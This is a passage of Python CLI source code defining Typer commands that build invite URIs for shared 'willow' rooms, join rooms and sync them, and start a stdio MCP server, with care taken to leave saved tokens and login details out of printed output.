    name: str = typer.Argument(..., help="Room name."),
    git_remote: str | None = typer.Option(None, "--git", help="Git remote URL or bare repo path."),
    ssh_target: str | None = typer.Option(
        None, "--ssh", help="SSH rsync target ([user@]host:/remote/path)."
    ),
    dir_path: Path | None = typer.Option(None, "--dir", help="Shared local or mounted directory."),
    http_url: str | None = typer.Option(
        None, "--http", help="Self-hosted `daisugi willow serve` HTTP URL."
    ),
    branch: str = typer.Option("main", "--branch", help="Git branch name for --git invite."),
    auth_token: str | None = typer.Option(
        None, "--auth-token", "--token", help="Optional Bearer auth secret for --http invite."
    ),
    show_token: bool = typer.Option(False, "--show-token", help="Include the room's saved token."),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Build a copy-pasteable willow:// invite URI and 1-line join command."""
    from opendaisugi.room import (
        INVITE_LOGIN_NOTE,
        INVITE_TOKEN_NOTE,
        RoomError,
        build_invite_uri,
        hide_url_secrets,
        read_room_remote,
        room_dir,
        validate_room_name,
    )

    chosen = sum(x is not None for x in (git_remote, ssh_target, dir_path, http_url))
    if chosen > 1:
        typer.echo(
            "error: pass at most one transport: --git, --ssh, --dir, or --http",
            err=True,
        )
        raise typer.Exit(code=2)

    token_left_out = False
    try:
        rid = validate_room_name(name)
        if chosen == 0:
            rdir = room_dir(rid, root=root)
            saved = read_room_remote(rdir)
            if saved is None:
                typer.echo(
                    "error: no saved remote in room.json; pass one of --git, --ssh, --dir, or --http",
                    err=True,
                )
                raise typer.Exit(code=2)
            transport = saved["transport"]
            target = saved["target"]
            eff_branch = saved.get("branch")
            eff_token = auth_token if auth_token is not None else saved.get("auth_token")
            if not show_token and auth_token is None and eff_token is not None:
                token_left_out, eff_token = True, None
        elif git_remote is not None:
            transport, target, eff_branch, eff_token = "git", git_remote, branch, None
        elif ssh_target is not None:
            transport, target, eff_branch, eff_token = "ssh", ssh_target, None, None
        elif dir_path is not None:
            transport, target, eff_branch, eff_token = "dir", str(dir_path), None, None
        else:
            assert http_url is not None
            transport, target, eff_branch, eff_token = "http", http_url, None, auth_token

        uri = build_invite_uri(rid, transport, target, branch=eff_branch, auth_token=eff_token)
    except RoomError as exc:
        _echo_room_error(exc, json_output=json_output)
        raise typer.Exit(code=2) from exc

    command = f'daisugi willow join "{uri}"'
    info: dict[str, Any] = {
        "room_id": rid,
        "transport": transport,
        "target": hide_url_secrets(target),
        "uri": uri,
        "command": command,
    }
    if transport == "git" and eff_branch:
        info["branch"] = eff_branch
    left_out = []
    if token_left_out:
        left_out.append("token")
        typer.echo(INVITE_TOKEN_NOTE, err=True)
    if info["target"] != target:
        left_out.append("login")
        typer.echo(INVITE_LOGIN_NOTE, err=True)
    if left_out:
        info["left_out"] = left_out
    if json_output:
        typer.echo(json.dumps(info, ensure_ascii=False))
        return
    typer.echo(f"uri: {uri}")
    typer.echo(f"join: {command}")


@willow_app.command("join")
def room_join_cmd(
    uri: str = typer.Argument(..., help="Invite URI (willow://<git|ssh|http|dir>/<room_id>?...)."),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Join a Willow room from an invite URI, save its default remote, and sync."""
    from opendaisugi.room import (
        PANDO_MISSING_NOTICE,
        RoomError,
        detect_pando_status,
        join_room,
    )

    try:
        rdir, res, room = join_room(uri, root=root)
    except RoomError as exc:
        _echo_room_error(exc, json_output=json_output)
        raise typer.Exit(code=2) from exc

    pando = detect_pando_status()
    if not pando["pando_detected"]:
        typer.echo(PANDO_MISSING_NOTICE, err=True)

    latest = room.latest_summary()
    info = {
        "room_id": room.room_id,
        "path": str(rdir),
        "sync": res.to_dict(),
        "status": {
            "digest": room.digest(),
            "events": len(room.delivered),
            "summaries": len(room.summaries),
            "heads": room.heads(),
            "quarantined": len(room.quarantine),
            "rejected": len(room.rejected) + len(room.rejected_summaries),
        },
        "latest_summary": latest,
        "pando_detected": pando["pando_detected"],
        "pando_stores": pando["pando_stores"],
    }
    if json_output:
        typer.echo(json.dumps(info, ensure_ascii=False))
        return
    typer.echo(f"joined: {room.room_id} ({res.transport})")
    typer.echo(f"path: {rdir}")
    typer.echo(
        f"synced: pulled={res.pulled_events}e/{res.pulled_summaries}s "
        f"pushed={res.pushed_events}e/{res.pushed_summaries}s"
    )
    typer.echo(f"digest: {info['status']['digest']}")
    typer.echo(f"events: {info['status']['events']}  summaries: {info['status']['summaries']}")
    if latest:
        typer.echo(f"latest: {latest}")


@willow_app.command("mcp")
def room_mcp_cmd(
    room: str | None = typer.Option(
        None,
        "--room",
        help="Optional default room name so MCP tool calls can omit 'room'.",
    ),
    root: Path | None = typer.Option(
        None, "--root", help="Rooms directory. Default: <data_dir>/rooms."
    ),
) -> None:
    """Run an opt-in stdio JSON-RPC 2.0 MCP server exposing 4 Willow room tools."""
    from opendaisugi.room import RoomError
    from opendaisugi.room_mcp import serve_stdio

    try:
        serve_stdio(default_room=room, root=root)
    except RoomError as exc:
        _echo_room_error(exc)
        raise typer.Exit(code=2) from exc


if __name__ == "__main__":  # enable `python -m opendaisugi.cli ...`
    main()
